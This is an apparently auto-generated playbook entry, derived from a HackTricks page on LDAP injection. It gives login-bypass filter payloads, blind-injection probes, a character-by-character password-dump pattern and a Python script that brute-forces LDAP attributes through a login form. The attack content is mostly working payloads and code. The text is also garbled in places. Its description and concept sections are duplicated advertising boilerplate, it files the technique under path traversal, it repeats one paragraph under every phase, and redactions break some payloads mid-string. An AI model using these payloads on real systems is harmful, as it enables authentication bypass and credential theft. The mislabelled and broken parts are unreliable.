# LDAP Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-33E1D72CFED086E7`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/ldap-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ldap-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. If you are interested in hacking career and hack the unhackable - we are hiring! (_fluent polish written and spoken required_). {% embed url="https://www.stmcyber.com/careers" %}

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. If you are interested in hacking career and hack the unhackable - we are hiring! (_fluent polish written and spoken required_). {% embed url="https://www.stmcyber.com/careers" %}

## Objective

Reproduce the documented solution for LDAP Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Login Bypass
- Login Bypass (command 2)
- Login Bypass (command 3)
- Blind LDAP Injection

## Tools

python, file

## Phases

### exploitation: Login Bypass

LDAP supports several formats to store the password: <REDACTED_SECRET>, md5, smd5, sh1, sha, crypt. So, it could be that independently of what you insert inside the password, it is hashed.

```bash
user=*
password=*
--> (&(user=*)(password=*))
# The asterisks are great in LDAPi
```

### exploitation: Login Bypass (command 2)

LDAP supports several formats to store the password: <REDACTED_SECRET>, md5, smd5, sh1, sha, crypt. So, it could be that independently of what you insert inside the password, it is hashed.

```bash
user=*)(&
password=*)(&
--> (&(user=*)(&)(password=<REDACTED_SECRET>
```

### exploitation: Login Bypass (command 3)

LDAP supports several formats to store the password: <REDACTED_SECRET>, md5, smd5, sh1, sha, crypt. So, it could be that independently of what you insert inside the password, it is hashed.

```bash
user=*)(|(&
pass=pwd)
--> (&(user=*)(|(&)(pass=pwd))
```

### exploitation: Blind LDAP Injection

You may force False or True responses to check if any data is returned and confirm a possible Blind LDAP Injection:

```bash
#This will result on True, so some information will be shown
Payload: *)(objectClass=*))(&objectClass=void
Final query: (&(objectClass= *)(objectClass=*))(&objectClass=void )(type=Pepi*))
```

### exploitation: Blind LDAP Injection (command 2)

You may force False or True responses to check if any data is returned and confirm a possible Blind LDAP Injection:

```bash
#This will result on True, so no information will be returned or shown
Payload: void)(objectClass=void))(&objectClass=void
Final query: (&(objectClass= void)(objectClass=void))(&objectClass=void )(type=Pepi*))
```

### exfiltration: Dump data

You can iterate over the ascii letters, digits and symbols:

```bash
(&(sn=administrator)(password=*))    : OK
(&(sn=administrator)(password=A*))   : KO
(&(sn=administrator)(password=B*))   : KO
...
(&(sn=administrator)(password=M*))   : OK
(&(sn=administrator)(password=<REDACTED_SECRET>  : KO
(&(sn=administrator)(password=<REDACTED_SECRET>  : KO
...
```

### recon: **Discover valid LDAP fields**

LDAP objects contains by default several attributes that could be used to save information. You can try to brute-force all of them to extract that info. You can find a list of default LDAP attributes here.

```python
#!/usr/bin/python3
import requests
import string
from time import sleep
import sys

proxy = { "http": "localhost:8080" }
url = "http://{target_ip}/login.php"
alphabet = string.ascii_letters + string.digits + "_@{}-/()!\"$%=^[]:;"

attributes = ["c", "cn", "co", "commonName", "dc", "facsimileTelephoneNumber", "givenName", "gn", "homePhone", "id", "jpegPhoto", "l", "mail", "mobile", "name", "o", "objectClass", "ou", "owner", "pager", "password", "sn", "st", "surname", "uid", "username", "userPassword",]

for attribute in attributes: #Extract all attributes
    value = ""
    finish = False
    while not finish:
        for char in alphabet: #In each possition test each possible printable char
            query = f"*)({attribute}={value}{char}*"
            data = {'login':query, 'password':'bla'}
            r = requests.post(url, data=data, proxies=proxy)
            sys.stdout.write(f"\r{attribute}: {value}{char}")
            #sleep(0.5) #Avoid brute-force bans
            if "Cannot login" in r.text:
                value += str(char)
                break

            if char == alphabet[-1]: #If last of all the chars, then, no more chars in the value
                finish = True
                print()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/ldap-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ldap-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
